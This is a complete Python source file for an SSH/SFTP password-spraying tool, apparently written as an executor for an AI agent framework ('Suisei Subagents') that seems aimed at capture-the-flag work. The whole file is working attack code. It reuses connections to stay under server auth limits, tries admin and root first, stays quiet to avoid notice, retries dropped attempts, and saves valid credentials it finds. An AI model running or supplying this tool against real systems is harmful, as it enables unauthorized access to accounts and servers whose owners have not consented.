#!/usr/bin/env python3
"""
Standard SSH/SFTP password-spray executor for Suisei Subagents.

Loss-free, connection-reusing spray runner built on `paramiko.Transport`:
  1. One TCP/KEX connection carries up to `--auths-per-conn` (default 5)
     `auth_password` attempts for a single user before reconnecting, cutting
     TCP/KEX handshake count and MaxStartups pressure by ~80% vs
     one-connection-per-password. OpenSSH enforces MaxAuthTries=6 per
     connection AND rejects username changes mid-connection ("Change of
     username or service not allowed"), so a batch is single-user and sized
     one attempt below the server cutoff.
  2. Never drops a password: banner/EOF/reset/timeout errors mean the
     *connection* died, not that the credential is wrong. The remaining
     untested passwords of the batch are re-enqueued after a staggered
     backoff sleep and retried on a fresh connection (up to `--max-retries`
     requeues per batch). Only a server-confirmed auth verdict counts as
     tested; anything that never reached sshd is reported UNANSWERED, never
     "wrong password".
  3. Defaults to low concurrency (`--threads 2`) and always sprays `admin`
     first, then `root`, ahead of every other enumerated user.
  4. Silent output: only `[HIT]`, lifecycle warnings and the final
     `[SUMMARY]` line are printed; per-pair auth rejections stay quiet.

Consumes the spray-ordered `user:password` pairs produced by
`cred_fuzz_gen.py --out-pairs` (password-outer, user-inner, so no single
account gets hammered), any `user:pass` file (e.g. default-creds `all.txt`),
or `--users` paired with `--password`.
"""

from __future__ import annotations

import argparse
import queue
import socket
import sys
import threading
import time
from pathlib import Path
from typing import Dict, List, Optional, Sequence, Tuple

try:
    import paramiko
    from paramiko.ssh_exception import (
        AuthenticationException,
        BadAuthenticationType,
        SSHException,
    )
except ImportError:  # allow --help and pure-function reuse on hosts without paramiko
    paramiko = None  # type: ignore[assignment]

    class SSHException(Exception):  # type: ignore[no-redef]
        """Stub so isinstance classification still runs (matches nothing real)."""

    AuthenticationException = SSHException  # type: ignore[assignment]
    BadAuthenticationType = SSHException  # type: ignore[assignment]

# Users that are always sprayed first, highest privilege first.
PRIORITY_USERS = ("admin", "root")


def is_soft_connection_error(exc: BaseException) -> bool:
    """
    Does this exception mean the connection died (retry the pairs on a fresh
    connection) rather than the server being definitively unreachable or the
    credential being wrong?
    """
    if isinstance(exc, (socket.timeout, ConnectionResetError, BrokenPipeError, EOFError)):
        return True
    if isinstance(exc, (ConnectionRefusedError, socket.gaierror)):
        # Nobody is listening / host unresolvable — deterministic, not congestion.
        return False
    if isinstance(exc, OSError):
        # Remaining network errors (unreachable, no route) — retryable.
        return True
    if isinstance(exc, SSHException):
        msg = str(exc).lower()
        return any(
            marker in msg
            for marker in (
                "banner",              # "Error reading SSH protocol banner"
                "connection reset",
                "connection closed",
                "connection lost",
                "timed out",
                "timeout",
                "unable to connect",
                "no existing session",
                "negotiation",
            )
        )
    return False


def order_users(users: Sequence[str]) -> List[str]:
    """Hoist admin (then root) to the front, preserving the order of the rest."""
    head = [u for u in users if u.lower() in PRIORITY_USERS]
    head.sort(key=lambda u: PRIORITY_USERS.index(u.lower()))
    tail = [u for u in users if u.lower() not in PRIORITY_USERS]
    return head + tail


def load_pairs(
    pairs_file: Optional[Path],
    users: List[str],
    password: str,
) -> List[Tuple[str, str]]:
    """
    Build the (user, password) work list.

    - pairs file lines `user:pass` are used verbatim (dedup, order preserved)
    - when --password is set, bare lines are treated as usernames
    - --users + --password adds every user paired with that password
    """
    pairs: List[Tuple[str, str]] = []
    seen = set()
    if pairs_file is not None and pairs_file.is_file():
        for raw in pairs_file.read_text(encoding="utf-8", errors="ignore").splitlines():
            line = raw.strip()
            if not line or line.startswith("#"):
                continue
            if ":" in line:
                user, pw = line.split(":", 1)
            elif password:
                user, pw = line, password
            else:
                continue
            user, pw = user.strip(), pw.strip()
            if user and pw and (user, pw) not in seen:
                seen.add((user, pw))
                pairs.append((user, pw))
    if users and password:
        for user in order_users(users):
            if (user, password) not in seen:
                seen.add((user, password))
                pairs.append((user, password))
    return pairs


def build_batches(
    pairs: List[Tuple[str, str]],
    auths_per_conn: int,
) -> List["Batch"]:
    """
    Group the (password-outer) pair list into single-user batches, each sized
    to one connection.

    Password priority order is preserved via block iteration: block `i` of the
    password axis (passwords i*K..i*K+K-1) is sprayed across all users —
    admin first — before block i+1 starts. So `admin` is always attempted
    first and every user's whole block rides exactly one connection.
    """
    grouped: Dict[str, List[str]] = {}
    for user, pw in pairs:
        grouped.setdefault(user, []).append(pw)
    # Dedup inside each user while keeping password priority order.
    for user in grouped:
        seen_pw = set()
        deduped: List[str] = []
        for pw in grouped[user]:
            if pw not in seen_pw:
                seen_pw.add(pw)
                deduped.append(pw)
        grouped[user] = deduped

    ordered_users = order_users(grouped.keys())
    batches: List[Batch] = []
    block = 0
    while True:
        emitted = False
        for user in ordered_users:
            chunk = grouped[user][block * auths_per_conn : (block + 1) * auths_per_conn]
            if chunk:
                emitted = True
                batches.append(Batch(user, chunk))
        if not emitted:
            break
        block += 1
    return batches


class Batch:
    """A single-user, single-connection unit of spray work."""

    __slots__ = ("user", "passwords", "tries")

    def __init__(self, user: str, passwords: List[str], tries: int = 0) -> None:
        self.user = user
        self.passwords = passwords
        self.tries = tries


class SprayStats:
    """Thread-safe counters and shared circuit-breaker state for all workers."""

    def __init__(self) -> None:
        self._lock = threading.Lock()
        self.tested = 0      # server delivered an auth verdict (hit or reject)
        self.hits = 0        # subset of tested: valid credentials
        self.requeues = 0    # password requeue events (informational)
        self.unanswered = 0  # pairs dropped after retries — never a verdict
        self.disabled = 0    # pairs skipped: sshd refuses password auth for the user
        self.consecutive_soft = 0
        self.consecutive_unreachable = 0
        self.cooldown_until = 0.0
        self.circuit_open_reason: Optional[str] = None

    def bump(self, name: str, n: int = 1) -> None:
        with self._lock:
            setattr(self, name, getattr(self, name) + n)

    def record_verdict(self) -> None:
        with self._lock:
            self.consecutive_soft = 0
            self.consecutive_unreachable = 0

    def record_soft(self, cooldown_sec: float, max_consecutive: int) -> bool:
        with self._lock:
            self.consecutive_soft += 1
            if cooldown_sec > 0:
                until = time.monotonic() + cooldown_sec
                if until > self.cooldown_until:
                    self.cooldown_until = until
            if max_consecutive > 0 and self.consecutive_soft >= max_consecutive:
                if self.circuit_open_reason is None:
                    self.circuit_open_reason = (
                        f"consecutive soft connection failures ({self.consecutive_soft})"
                    )
                return True
            return False

    def record_unreachable(self, max_consecutive: int) -> bool:
        with self._lock:
            self.consecutive_unreachable += 1
            if max_consecutive > 0 and self.consecutive_unreachable >= max_consecutive:
                if self.circuit_open_reason is None:
                    self.circuit_open_reason = (
                        f"target persistently unreachable ({self.consecutive_unreachable}x)"
                    )
                return True
            return False

    def get_cooldown_remaining(self) -> float:
        with self._lock:
            return max(0.0, self.cooldown_until - time.monotonic())


class Worker(threading.Thread):
    """
    One spray worker.

    Pops single-user batches from the shared queue; one batch = one Transport
    connection carrying up to `auths_per_conn` password attempts. Soft
    connection errors re-enqueue the remaining passwords instead of counting
    them as tested — network congestion is never a wrong password.
    """

    def __init__(
        self,
        worker_id: int,
        host: str,
        port: int,
        service: str,
        opts: argparse.Namespace,
        work: "queue.Queue[Batch]",
        hits: List[Tuple[str, str]],
        stats: SprayStats,
        disabled_users: set,
        stop: threading.Event,
    ) -> None:
        super().__init__(daemon=True, name=f"ssh-spray-{worker_id}")
        self.worker_id = worker_id
        self.host = host
        self.port = port
        self.service = service
        self.opts = opts
        self.work = work
        self.hits = hits
        self.stats = stats
        self.disabled_users = disabled_users
        self.stop = stop
        self.transport: Optional[paramiko.Transport] = None

    # -- connection lifecycle ------------------------------------------------

    def close(self) -> None:
        if self.transport is not None:
            try:
                self.transport.close()
            except Exception:
                pass
            self.transport = None

    # -- retry plumbing -------------------------------------------------------

    def backoff_for(self, tries: int) -> float:
        """Soft-error backoff, capped, with a worker-id stagger to de-sync fixes."""
        base = min(self.opts.backoff * (tries + 1), self.opts.max_backoff)
        return base * (1.0 + 0.3 * self.worker_id)

    def wait_cooldown(self) -> bool:
        """Sleep through shared congestion cooldown or worker delay. Returns False if stopped."""
        delay = self.stats.get_cooldown_remaining()
        if delay <= 0 and self.opts.delay > 0:
            delay = self.opts.delay
        if delay <= 0:
            return not self.stop.is_set()
        deadline = time.monotonic() + delay
        while not self.stop.is_set():
            rem = deadline - time.monotonic()
            if rem <= 0:
                return True
            time.sleep(min(0.25, rem))
        return False

    def soft_fail(self, batch: Batch, remaining: List[str], why: str) -> None:
        """
        The connection died before sshd answered these passwords: sleep a
        backoff (and set a shared cooldown so sibling workers do not pile on),
        then re-enqueue the REMAINING ones as a fresh batch. Retries exhausted
        or circuit opened -> every remaining password is reported UNANSWERED,
        never counted as a wrong-password verdict.
        """
        self.close()
        if not remaining:
            return
        wait_sec = self.backoff_for(batch.tries)
        tripped = self.stats.record_soft(wait_sec, self.opts.circuit_threshold)
        if tripped:
            self.stats.bump("unanswered", len(remaining))
            self.stop.set()
            return
        if batch.tries >= self.opts.max_retries:
            self.stats.bump("unanswered", len(remaining))
            print(
                f"[ssh_spray] UNANSWERED {batch.user} ({len(remaining)} password(s)) after "
                f"{batch.tries} requeues ({why}) — never reached the server, "
                f"NOT a wrong-password verdict",
                flush=True,
            )
            return
        time.sleep(wait_sec)
        if self.stop.is_set():
            self.stats.bump("unanswered", len(remaining))
            return
        self.stats.bump("requeues", len(remaining))
        self.work.put(Batch(batch.user, remaining, batch.tries + 1))

    def requeue_safety(self, batch: Batch, remaining: List[str], why: str) -> None:
        """Safety net so an unexpected worker error can never strand pairs."""
        if not remaining:
            return
        if self.stop.is_set() or batch.tries >= self.opts.max_retries:
            self.stats.bump("unanswered", len(remaining))
            print(
                f"[ssh_spray] UNANSWERED {batch.user} ({len(remaining)} password(s)) "
                f"({why}) — never reached the server, NOT a wrong-password verdict",
                flush=True,
            )
            return
        self.stats.bump("requeues", len(remaining))
        self.work.put(Batch(batch.user, remaining, batch.tries + 1))

    # -- batch processing ------------------------------------------------------

    def reconnect(self) -> None:
        sock = socket.create_connection((self.host, self.port), timeout=self.opts.connect_timeout)
        try:
            sock.settimeout(self.opts.auth_timeout)
            self.transport = paramiko.Transport(sock)
            self.transport.banner_timeout = self.opts.banner_timeout
            self.transport.handshake_timeout = self.opts.banner_timeout
            if hasattr(self.transport, "auth_timeout"):
                self.transport.auth_timeout = self.opts.auth_timeout
            self.transport.start_client(timeout=self.opts.banner_timeout)
        except BaseException:
            try:
                sock.close()
            except OSError:
                pass
            self.transport = None
            raise

    # -- main loop -----------------------------------------------------------

    def run(self) -> None:
        if self.worker_id > 0 and self.opts.threads > 1:
            stagger = min(1.5, 0.25 * self.worker_id)
            time.sleep(stagger)
        while not self.stop.is_set():
            if not self.wait_cooldown():
                return
            try:
                batch = self.work.get_nowait()
            except queue.Empty:
                return
            if batch.user in self.disabled_users:
                self.stats.bump("disabled", len(batch.passwords))
                continue
            try:
                self.process_batch(batch)
            except Exception as exc:  # noqa: BLE001 — never strand a batch
                self.requeue_safety(batch, batch.passwords, f"worker error: {type(exc).__name__}")
                self.close()

    def process_batch(self, batch: Batch) -> None:
        # One fresh connection per batch (single user, <= auths_per_conn attempts).
        try:
            self.reconnect_and_run(batch)
        except Exception as exc:  # noqa: BLE001 — classified: congestion vs definitive
            if is_soft_connection_error(exc):
                self.soft_fail(batch, batch.passwords, type(exc).__name__)
            else:
                self.close()
                self.stats.bump("unanswered", len(batch.passwords))
                print(
                    f"[ssh_spray] UNREACHABLE target={self.host}:{self.port} "
                    f"({type(exc).__name__}: {exc}) — {len(batch.passwords)} password(s) "
                    f"for {batch.user} unanswered, NOT tested",
                    flush=True,
                )
                if self.stats.record_unreachable(max(3, self.opts.threads * 2)):
                    self.stop.set()

    def reconnect_and_run(self, batch: Batch) -> None:
        self.close()
        self.reconnect()

        for idx, pw in enumerate(batch.passwords):
            if self.stop.is_set():
                remaining = batch.passwords[idx:]
                if remaining:
                    self.close()
                    # Stopping is deliberate: report what never ran, without retries.
                    self.stats.bump("unanswered", len(remaining))
                return
            if batch.user in self.disabled_users:
                self.close()
                self.stats.bump("disabled", len(batch.passwords) - idx)
                return
            if self.transport is None or not self.transport.is_active():
                # Fresh connection for the rest of the batch.
                try:
                    self.reconnect()
                except Exception as exc:  # noqa: BLE001
                    if is_soft_connection_error(exc):
                        self.soft_fail(batch, batch.passwords[idx:], type(exc).__name__)
                    else:
                        self.close()
                        self.stats.bump("unanswered", len(batch.passwords) - idx)
                        print(
                            f"[ssh_spray] UNREACHABLE target={self.host}:{self.port} "
                            f"({type(exc).__name__}: {exc}) — remaining passwords for "
                            f"{batch.user} unanswered, NOT tested",
                            flush=True,
                        )
                        if self.stats.record_unreachable(max(3, self.opts.threads * 2)):
                            self.stop.set()
                    return
            try:
                result = self.transport.auth_password(batch.user, pw)
            except BadAuthenticationType as exc:
                allowed = getattr(exc, "allowed_types", None) or ["?"]
                print(
                    f"[ssh_spray] password-auth refused for {batch.user} at "
                    f"{self.service}://{self.host}:{self.port} "
                    f"(allowed: {', '.join(allowed)})",
                    flush=True,
                )
                self.stats.record_verdict()
                self.disabled_users.add(batch.user)
                self.stats.bump("disabled", len(batch.passwords) - idx)
                self.close()
                return
            except AuthenticationException:
                if not self.transport.is_active():
                    # Transport died mid-auth (paramiko re-raises the underlying
                    # EOF/socket error as an AuthenticationException) — retry the
                    # password, never count it as tested.
                    self.soft_fail(batch, batch.passwords[idx:], "transport died mid-auth")
                    return
                # Server answered: wrong password. Stay silent per the skill rule.
                self.stats.record_verdict()
                self.stats.bump("tested")
                continue
            except Exception as exc:  # noqa: BLE001 — unknown auth-path failure
                if is_soft_connection_error(exc):
                    self.soft_fail(batch, batch.passwords[idx:], type(exc).__name__)
                else:
                    # Unknown hard error: never silently miscount as a verdict.
                    self.close()
                    self.stats.bump("unanswered")
                    print(
                        f"[ssh_spray] UNANSWERED {batch.user}:*** ({type(exc).__name__}) "
                        f"— attempt errored before a verdict, NOT tested",
                        flush=True,
                    )
                return

            # auth_password returned without raising -> the server answered.
            self.stats.record_verdict()
            self.stats.bump("tested")
            if isinstance(result, list) and result:
                # PartialAuthentication: this password was correct but the
                # server demands a second factor (OTP/2FA).
                self.stats.bump("hits")
                self.hits.append((batch.user, pw))
                print(
                    f"[HIT] {batch.user}:{pw} target={self.service}://{self.host}:{self.port} "
                    f"(partial auth: needs {', '.join(result)} — password is valid, "
                    f"second factor required)",
                    flush=True,
                )
                self.close()
                if self.opts.stop_on_hit:
                    self.stop.set()
                    return
                continue
            if self.transport.is_authenticated():
                self.stats.bump("hits")
                self.hits.append((batch.user, pw))
                print(
                    f"[HIT] {batch.user}:{pw} target={self.service}://{self.host}:{self.port}",
                    flush=True,
                )
                self.close()
                if self.opts.stop_on_hit:
                    self.stop.set()
                    return
                continue
            # Returned cleanly without exception/auth: defensive requeue path.
            self.soft_fail(batch, batch.passwords[idx:], "auth returned without verdict")
            return
        self.close()


def parse_target(target: str, default_port: int) -> Tuple[str, int]:
    """Split `host`, `host:port` or `[v6]:port` into (host, port)."""
    if target.startswith("["):
        end = target.find("]")
        if end == -1:
            raise SystemExit(f"[ssh_spray] FATAL: bad IPv6 target {target!r}")
        host = target[1:end]
        rest = target[end + 1 :]
        if rest.startswith(":"):
            return host, int(rest[1:])
        return host, default_port
    if target.count(":") == 1:
        host, _, port_s = target.rpartition(":")
        try:
            return host, int(port_s)
        except ValueError:
            raise SystemExit(f"[ssh_spray] FATAL: bad port in target {target!r}")
    return target, default_port


def main() -> None:
    parser = argparse.ArgumentParser(
        description=(
            "Loss-free connection-reusing SSH/SFTP password spray executor "
            "(one paramiko.Transport reused for up to N single-user auth_password attempts)."
        )
    )
    parser.add_argument("target", help="host[:port] to spray (e.g. 10.0.0.5 or 10.0.0.5:2222)")
    parser.add_argument("--port", type=int, default=22, help="port when target is host-only (default: 22)")
    parser.add_argument(
        "--service",
        default="ssh",
        help="protocol label for output / record_fact paths (ssh, sftp...; this script speaks the SSH transport)",
    )
    parser.add_argument(
        "--pairs",
        help="path to user:pass lines (cred_fuzz_gen.py --out-pairs output or default-creds all.txt)",
    )
    parser.add_argument("--users", help="comma-separated usernames paired with --password")
    parser.add_argument(
        "--password",
        help="single password to spray across --users (or to pair with bare-user lines in --pairs)",
    )
    parser.add_argument(
        "--threads",
        type=int,
        default=2,
        help="worker count (default: 2; keep <= 2 behind PHP/HTTP-tunneled relays)",
    )
    parser.add_argument(
        "--auths-per-conn",
        type=int,
        default=5,
        help="single-user password attempts per connection before reconnect (default: 5, within MaxAuthTries=6)",
    )
    parser.add_argument(
        "--connect-timeout",
        type=float,
        default=8.0,
        help="TCP connect timeout seconds (default: 8)",
    )
    parser.add_argument(
        "--banner-timeout",
        type=float,
        default=15.0,
        help="SSH banner/KEX handshake timeout seconds (default: 15)",
    )
    parser.add_argument(
        "--auth-timeout",
        type=float,
        default=15.0,
        help="per-auth socket/response timeout seconds so stalled relays cannot hang forever (default: 15)",
    )
    parser.add_argument(
        "--delay",
        type=float,
        default=0.0,
        help="optional per-batch pacing delay seconds between connections (default: 0)",
    )
    parser.add_argument(
        "--backoff",
        type=float,
        default=1.5,
        help="base soft-error requeue backoff seconds (default: 1.5)",
    )
    parser.add_argument(
        "--max-backoff",
        type=float,
        default=20.0,
        help="cap for backoff seconds (default: 20)",
    )
    parser.add_argument(
        "--max-retries",
        type=int,
        default=5,
        help="soft-error requeues per batch before reporting it unanswered (default: 5)",
    )
    parser.add_argument(
        "--circuit-threshold",
        type=int,
        default=12,
        help="trip circuit breaker after N consecutive soft failures with 0 verdicts (default: 12; 0 disables)",
    )
    parser.add_argument("--stop-on-hit", action="store_true", help="stop the whole spray on the first hit")
    parser.add_argument("--out-hits", help="write discovered user:password hits to this file")
    args = parser.parse_args()

    if paramiko is None:
        print(
            "[ssh_spray] FATAL: paramiko is required (available via /opt/ctf-venv on PATH)",
            file=sys.stderr,
        )
        raise SystemExit(2)

    host, port = parse_target(args.target, args.port)
    pairs_file = Path(args.pairs) if args.pairs else None
    users = [u.strip() for u in args.users.split(",") if u.strip()] if args.users else []
    if pairs_file is None and not (users and args.password):
        print(
            "[ssh_spray] FATAL: no work — provide --pairs <file> or --users a,b,c --password p",
            file=sys.stderr,
        )
        raise SystemExit(2)

    pairs = load_pairs(pairs_file, users, args.password or "")
    if not pairs:
        print("[ssh_spray] FATAL: no (user, password) pairs to try", file=sys.stderr)
        raise SystemExit(2)

    batches = build_batches(pairs, max(1, args.auths_per_conn))

    stats = SprayStats()
    hits: List[Tuple[str, str]] = []  # appended by workers (atomic), read after join()
    disabled_users: set = set()
    stop = threading.Event()

    work: "queue.Queue[Batch]" = queue.Queue()
    for batch in batches:
        work.put(batch)

    threads_used = max(1, min(args.threads, len(batches)))
    first_users: List[str] = []
    for batch in batches:
        if batch.user not in first_users:
            first_users.append(batch.user)
    print(
        f"[ssh_spray] start target={args.service}://{host}:{port} pairs={len(pairs)} "
        f"users={len(first_users)} threads={threads_used} "
        f"auths_per_conn={args.auths_per_conn} first_user={first_users[0]}",
        flush=True,
    )

    workers = [
        Worker(i, host, port, args.service, args, work, hits, stats, disabled_users, stop)
        for i in range(threads_used)
    ]
    for w in workers:
        w.start()
    for w in workers:
        w.join()

    if stats.circuit_open_reason:
        drained = 0
        while True:
            try:
                rem = work.get_nowait()
            except queue.Empty:
                break
            drained += len(rem.passwords)
        if drained > 0:
            stats.bump("unanswered", drained)
        print(
            f"[ssh_spray] CIRCUIT_OPEN ({stats.circuit_open_reason}) — aborted early to avoid "
            f"crashing/banning target; check relay or rescan subnet for IP/container drift",
            flush=True,
        )

    if args.out_hits and hits:
        out_path = Path(args.out_hits)
        out_path.parent.mkdir(parents=True, exist_ok=True)
        out_path.write_text("\n".join(f"{u}:{p}" for u, p in hits) + "\n", encoding="utf-8")

    summary = (
        f"[SUMMARY] tested={stats.tested} hits={stats.hits} "
        f"requeued={stats.requeues} unanswered={stats.unanswered} "
        f"auth_disabled={stats.disabled}"
    )
    if stats.unanswered:
        summary += " — unanswered pairs were NOT tested, do not record them as failed"
    print(summary, flush=True)
    raise SystemExit(0 if stats.hits else 1)


if __name__ == "__main__":
    main()
